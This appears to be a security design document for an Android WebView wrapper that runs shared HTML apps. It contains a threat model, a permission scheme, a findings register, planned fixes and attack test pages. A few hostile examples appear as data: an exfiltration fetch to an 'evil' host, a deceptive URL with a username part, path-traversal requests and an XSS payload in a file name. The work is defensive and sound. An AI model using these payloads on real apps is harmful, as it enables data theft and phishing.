# HTML Vault — security model, permissions and inspection

Why this exists: once people share `.html` files with each other, **every app in the vault is
untrusted code with internet access** unless the wrapper says otherwise. This document
sets the rules, lists what's wrong today, and gives a repeatable way to inspect the code.

Status of this document: written from reading the code at commit `c241778` (v2).
Nothing here was run on a device. Items marked *design-time* are for features not built yet
(file API, extensions), so they can be built right the first time.

---

## 1. Threat model

| Who | Trust |
|---|---|
| You and the vault folder | Trusted |
| The wrapper (APK) | Trusted: it is the enforcement point |
| An HTML app someone shared | **Untrusted.** It is arbitrary JavaScript |
| Extensions in the vault (future) | Same trust as the page; **cannot enforce anything** |
| Web pages opened via links | Untrusted, but isolated in the browser |

What a hostile shared app could try:

| Attack | How, today | Defence (section 4) |
|---|---|---|
| Steal other apps' saved data | `fetch()` another app's visible file, then send it over the network | Per-app origin + network off by default |
| Steal its own user's data | `fetch("https://evil/?d=" + data)`, or an `<img>` with data in the URL | Content-Security-Policy `connect-src`/`img-src` |
| Phishing / spam | `AppHost.openUrl("https://fake-login…")` in a loop | Consent + rate limit + domain shown to the user |
| Fake the app's identity | File named `evil/langbook-kr.html` gets app id `langbook-kr` and its data | Per-app origin; id from the folder, not the file name |
| Read files it shouldn't | Forge a file-registry entry that points at another file | Registry outside anything a page can write (#10) |
| Fill the phone | `saveState` / `saveFile` with huge strings in a loop | Size caps and a bounded queue |
| Reach the bridge from a third-party iframe | `AppHost` is injected into every frame | `addWebMessageListener` with allowed origins |

Out of scope: a rooted phone, a malicious Android, a compromised GitHub account (see #18).

---

## 2. Permission model

### Direction: **default off, grant per app**, not "everything on, user turns off"

"Everything on unless disabled" fails for an open project: nobody audits a shared file before
opening it, so the default decides what actually happens. The model Android itself uses
works better:

1. **The app declares** what it wants in an optional `app.json` next to it.
2. **The user decides** the first time (and can change it later).
3. **The wrapper enforces** on every call, in Kotlin.

```
app.json  (written by the app's author: a REQUEST, never a grant)
{ "permissions": ["openUrl", "pickFile"], "network": ["papago.naver.com"] }
```

### Where grants live

**In the app's private storage** (`SharedPreferences`), keyed by app id, **not in the vault.**
If grants were a file in the vault, a shared app could ship with its own approval, and a
`saveState` call could rewrite it. Consequence: grants are per device and reset on
reinstall. That is the safe default. (If you want grants to survive reinstall, store a
signed or user-confirmed copy; not planned.)

### The permissions

| Permission | Gates | Default | Notes |
|---|---|---|---|
| `state` | `loadState`, `saveState` | **On** | Needed by every app; capped in size (#13) |
| `saveFile` | `saveFile`, `saveFileStart/Chunk/End`, `shareFile` | **On** | Only into that app's `.htmlvault/<app>/` folder; capped. `shareFile` only sends that app's own `backups/` files, and the user picks the target in Android's share sheet |
| `pickFile` | `pickFile`, `fileUrl`, `fileInfo`, `releaseFile` | Ask | The user's own picker is already a consent step, so this is a low-risk "ask" |
| `openUrl` | `AppHost.openUrl` | Ask | Plus the confirm dialog below, even when granted |
| `network` | `fetch`/XHR/WebSocket/`<img>`/etc. to other hosts | **Off** | Enforced with a CSP header (section 4.3). Can be a list of hosts |
| `media` | `nowPlaying`, `stopPlaying` | Ask | Media notification + keeps playing with the screen off. The text is page-written, so the notification also shows the app id (sub-text) to make spoofing obvious; capped at 200 chars |
| camera, microphone, location | WebView `onPermissionRequest` | **Off** | Already denied: the WebView client doesn't implement them. Keep it that way |
| `extensions` | Loading extensions for this app | Ask | Section 5 |

**Existing apps keep working** (Langbook): with no `app.json`, an app gets the defaults above.
`state`, `saveFile` and `openUrl` (with the confirm dialog) cover everything Langbook uses
today. If a default turns out to break an app, the user can turn it on.

### Per-app switches (UI)

Long-press an app in the list → **Permissions** → one switch per row above, with
"what this lets the app do" under each. Changing one takes effect at the next open.

### Enforcement rules (important)

- Check the grant **inside each `@JavascriptInterface` method**, using the current app id.
  Denied → return an error / empty value and show nothing. Never trust a flag the page sends.
- **Extensions are JavaScript in the same page**, so they can't grant or bypass anything.
  Anything they call goes through the same native checks.
- Unknown permission names in `app.json` are ignored, not errors.

---

## 3. Findings register

Numbers 1–9 are from the original review (README, section "v1.5"); 10+ are new.
Severity: **High** = data theft or takeover possible by a hostile app today. **Medium** = abuse or
data corruption. **Low** = hardening.

| # | Sev | Status | Finding | Fix |
|---|---|---|---|---|
| 1 | High | Partly fixed | Hidden `.htmlvault/` is no longer served, but any page can still `fetch()` other apps' visible files **and send anything out**: `INTERNET` is allowed and there is no CSP (`AppActivity.kt`, `Client.shouldInterceptRequest`) | Per-app origin (#2) + CSP header (4.3) |
| 2 | High | Open | One origin `vault.local` for all apps: shared `localStorage`, cross-app `fetch`; app id comes from the **file name** and can be faked (`appIdOf`) | `https://<app>.vault.local/`; id from folder or file stem, reject duplicates |
| 3 | High | Open | `addJavascriptInterface` exposes `AppHost` to **every frame**, including third-party iframes. `info()` also leaks the folder name | `WebViewCompat.addWebMessageListener` / document-start script restricted to the app's origin |
| 10 | High | Fixed in v2.1 (unverified on device) | Planned `files.json` in `.htmlvault/<app>/` is reachable by the page itself: `saveState("files", …)` writes it and `loadState("files")` reads it. A forged record (`uri` of another file under the vault tree) would let `fileUrl` serve **any vault file, including other apps' data** | Keep the file registry in app-private storage (a persisted URI grant doesn't survive a reinstall anyway). If it must be in the vault, reserve the name in `saveState`/`loadState` and refuse any `uri` under the vault tree |
| 11 | High | Open | `openUrl` and link redirects open the browser with **no consent, no rate limit, any time** (`Bridge.openUrl`, `shouldOverrideUrlLoading`). Phishing, tab spam, and the URL itself can carry stolen data | Section 4.2 |
| 12 | Medium | Built in v2.1 (unverified on device) | `fileUrl` / file requests must only answer ids that belong to the **app currently open**, and the id must be unguessable (random, not a counter) | Per-app id table; `SecureRandom` |
| 13 | Medium | Open | No size limit or queue bound on `saveState` / `saveFile` (this extends #9): a page can fill storage or memory | Cap each call (e.g. 8 MB), cap total per app, bounded queue |
| 14 | Medium | *Design-time* | Extension layer: an extension with the same trust as the page must not be able to add grants, read other apps' extension folders, or be fetched by pages | `.htmlvault/_ext/` stays hidden, per-app opt-in, grants stay native |
| 15 | Low | Open | `Vault.safeName` maps every unsafe character to `_`, so `My App.html` and `My_App.html` **share a data folder** (and `saveState` keys `a b` / `a_b` collide) | Reject on collision, or use an encoding that's one-to-one |
| 4 | Medium | Fixed | Unsafe link schemes | Only http/https/mailto leave the app |
| 5 | Medium | Fixed | Crash on unreadable file | 404 |
| 7 | Low | Fixed in v2.1 | `allowBackup` not disabled; backup would carry the app's prefs (including future grants) to another device | `android:allowBackup="false"` |
| 16 | Low | Built into `reply()` in v2.1 | `evaluateJavascript` calls that put values into script text (the planned `appHostResult`) are an injection risk if the value isn't encoded | Always pass `JSONObject.quote()` for both arguments, never string-concatenate raw data (file names are attacker-chosen) |
| 17 | Low | Open | Responses have no `X-Content-Type-Options: nosniff`; unknown types fall back to `application/octet-stream` | Add the header |
| 6 | Low | Fixed once the secrets are set | CI shipped a debug APK whose key changed between runs, so updates failed (it happened: a v1 APK stayed installed) | Debug build signed with a fixed key from GitHub secrets `KEYSTORE_B64` + `KEYSTORE_PASSWORD`; the key and password are backed up outside the repo |
| 18 | Low | Open | Workflow actions pinned by tag, not commit hash; `assembleDebug` only | Pin hashes, enable Dependabot for Gradle and Actions |
| 8, 9 | Low | 8 fixed, 9 open | CI token read-only (fixed); size limits (see #13) | |

---

## 4. Fixes in detail

### 4.1 Per-app origin (#1, #2, #3)

- Serve `https://<app-id>.vault.local/…`. `shouldInterceptRequest` accepts only that
  host for the app that's open; any other host's request for a vault file is refused.
- Do it early: changing an app's origin resets its `localStorage`.
- Derive the id from the **folder or file stem** and reject two apps with the same id.
- Expose the bridge only to that origin (`addWebMessageListener` with
  `allowedOriginRules`), so an iframe from another host never gets `AppHost`.

### 4.2 `openUrl` (#11)

Rules, in order of importance:

1. **Confirm dialog showing the domain**: "*Langbook* wants to open **papago.naver.com**" with
   `Open` / `Cancel` / `Always allow this site for this app`. Show the host in large text,
   not the full URL (long URLs hide the real host).
2. **Per-site allowlist**: allowed hosts are stored natively per app, not in the vault. `app.json` may
   *suggest* hosts, but only the user's approval saves them.
3. **Rate limit**: at most one dialog at a time and a few per minute; extra calls are dropped. A
   page that spams gets `openUrl` switched off for that session.
4. **Same rules for navigations**, not only for `AppHost.openUrl`: use `req.hasGesture()`
   in `shouldOverrideUrlLoading` and treat redirects as if they were calls with no gesture (dialog, not silent).
5. **http**: allowed (Langbook's audio links are `http://`), but the dialog says "not encrypted".
6. Only `http`, `https`, `mailto` (already so). Reject URLs with a username part (`https://paypal.com@evil.com`).

Known limit: a granted `openUrl` still lets the page put data into a URL the user taps through.
The dialog shows the host, and `network` stays off, but a user who approves a hostile host
can be phished. That's the residual risk, and it's the user's call.

### 4.3 Network off by default (#1)

`WebResourceResponse` headers are ours, so for every HTML response add:

```
Content-Security-Policy: default-src 'self' 'unsafe-inline' 'unsafe-eval' data: blob:;
                         connect-src 'self'; img-src 'self' data: blob:;
                         media-src 'self' blob:; frame-src 'self'; form-action 'self'
```

(`'unsafe-inline'` is needed because single-file apps have inline scripts. The CSP is
for **blocking where data goes**, not for stopping script execution.) With the `network`
permission granted for specific hosts, add them to `connect-src`/`img-src`. Test it against
Langbook: it makes no requests of its own, so it must still work fully.

Limit: a CSP set by an `<meta>` tag in the page can't be removed by the page, but the page
can still try navigations, which is why 4.2 covers navigations. Also check
`Link:` prefetch / `<a ping>`; they fall under the same `connect-src`.

### 4.4 Caps (#13)

`saveState`/`saveFile`: reject over 8 MB per call, 100 MB per app in `.htmlvault/<app>/`; the
write queue holds at most N pending jobs (drop the oldest *state* write for the same key, since the newest wins).
Show one toast per session, not per call.

### 4.5 Files API design rules (#10, #12, #16) — build into the new feature

- Registry in app-private storage, `{appId → {id → {uri, name, mime, size}}}`.
- ids: `f_` + 12 random base36 characters from `SecureRandom`.
- Before serving: the id is in the **current** app's table, the persisted permission still exists,
  and the `uri` is **not** inside the vault tree.
- `Access-Control-Allow-Origin: *` on file responses is only safe because the ids are secret
  and per app. Don't reuse it on vault files.
- `pickFile` is gated by the `pickFile` grant, one picker at a time; a second call while one is open returns `busy`.
- `appHostResult` is called with both arguments encoded by `JSONObject.quote()`.
- `saveFileStart` handles are per app, capped (e.g. 4 open at once), and closed in `onDestroy`.

---

## 5. Extensions and security (design-time)

- Live in `.htmlvault/_ext/<name>/`: hidden from pages (dot rule). A page can't read or replace them.
- Run **only in the app that opted in**, at document start, only on that app's origin.
- Have no more authority than the page. Grants, caps and the dialogs of section 4 all
  sit in Kotlin underneath them.
- An extension that changes after you approved it should ask again: store a hash of the
  files at approval time, in app-private storage.
- Shared extensions are shared **code**. Treat them exactly like shared apps.

---

## 6. How to inspect (repeatable)

### 6.1 Before every release: 15-minute pass

| Step | How |
|---|---|
| Diff review | `git diff <last-release>..HEAD -- app/` and read every change touching `Bridge`, `Client`, `Vault.resolve`, the manifest |
| Bridge surface | `grep -n "JavascriptInterface" -A3 app/src/main/java/com/htmlvault/*.kt`. For **each** method answer: who can call it, what does it touch, is the grant checked, is the input capped? |
| Entry points | `grep -n "exported\|intent-filter" app/src/main/AndroidManifest.xml`: only `MainActivity` may be exported |
| Permissions | `grep -n "uses-permission"`: each one has a reason written next to it |
| Dependencies | Bump `androidx` versions; read release notes for WebView / browser |
| Lint | `./gradlew lintDebug`; read security-category items |
| Test pages | Run the attack pages in 6.2 on a phone and confirm each is **blocked** |

### 6.2 Attack test pages (put in `security-tests/`, outside the vault's real apps)

One small HTML each; the page prints PASS if the attack **fails**.

| Test | Tries | Should happen |
|---|---|---|
| `t-fetch-hidden.html` | `fetch("/.htmlvault/x/y.json")`, `fetch("/..%2f…")`, `fetch("/.%2e/")` | 404 / blocked |
| `t-fetch-other-app.html` | `fetch` another app's file; read its `localStorage` | Blocked once per-app origins exist |
| `t-exfil.html` | `fetch`, `new Image().src`, `navigator.sendBeacon`, `WebSocket`, `<form>` post to an external host | Blocked by CSP when `network` is off |
| `t-openurl-spam.html` | `openUrl` 50× in a loop, and from `onload` | At most one dialog; rest dropped |
| `t-openurl-schemes.html` | `intent:`, `tel:`, `file:`, `content:`, `javascript:`, `https://a@b.com` | Rejected or shown with the real host |
| `t-bridge-iframe.html` | Iframe with a remote URL checks `window.AppHost` | `undefined` |
| `t-spoof-id.html` | File named `evil/langbook-kr.html` | Gets its own data, or is refused |
| `t-flood.html` | `saveState` with 50 MB; 10 000 small calls | Rejected / queue bounded |
| `t-files-forge.html` | `saveState("files", forged)`; `fileUrl` of a guessed id; another app's id | `""` for each |
| `t-xss-name.html` | Pick a file named `");alert(1);//.mp3` | Name shows as text, no script runs |
| `t-range.html` | Range request beyond the end, negative, overlapping, `bytes=-5` | 416 or correct 206, no crash, no whole-file read |

Each fix in section 3 should land together with the test page that proves it.

### 6.3 Looking at a running app

- Debug builds only: `WebView.setWebContentsDebuggingEnabled(BuildConfig.DEBUG)`, then
  Chrome → `chrome://inspect` to see the console, network (CSP violations appear there) and storage.
- `adb logcat | findstr /i "htmlvault chromium"`.
- Look at what the app really has on the phone: `adb shell run-as com.htmlvault ls -R` (debug builds only).
- Check the built APK: `apkanalyzer manifest print app-debug.apk`, and confirm
  `debuggable` is **false** in the release.

### 6.4 Sharing apps safely (for the open-project side)

- Put in the README: "Shared apps are programs. Open only those you trust, and read the permissions dialog."
- Ship a **permission summary** for each app: first open shows what it asks for, in plain words.
- Never ask a user to paste anything into an app's settings that came from someone else's page.

---

## 7. Order of work

1. File API (with 4.5) and `allowBackup=false`: small and unblocks Silary.
2. Permission store + enforcement skeleton (section 2) with `state`/`saveFile` on by default: no
   behaviour change for Langbook.
3. `openUrl` dialog and rate limit (4.2).
4. Per-app origin + bridge only on that origin (4.1). **Do before many apps are shared**, because
   it resets each app's `localStorage`.
5. CSP + `network` permission (4.3).
6. Caps (4.4), `nosniff`, id collision handling (#15, #17).
7. Test pages (6.2) written alongside each step; release signing (#6).
8. Extension loader (section 5) only after 2–4 exist, so extensions never get ahead of the security.

## 8. Reporting and tracking

For an open project: add `SECURITY.md` at the repo root once public (how to report privately, GitHub's
private vulnerability reporting), keep this register as the source of truth, and give each fix a
commit message that names the finding number (`Fix #11: confirm before openUrl`).
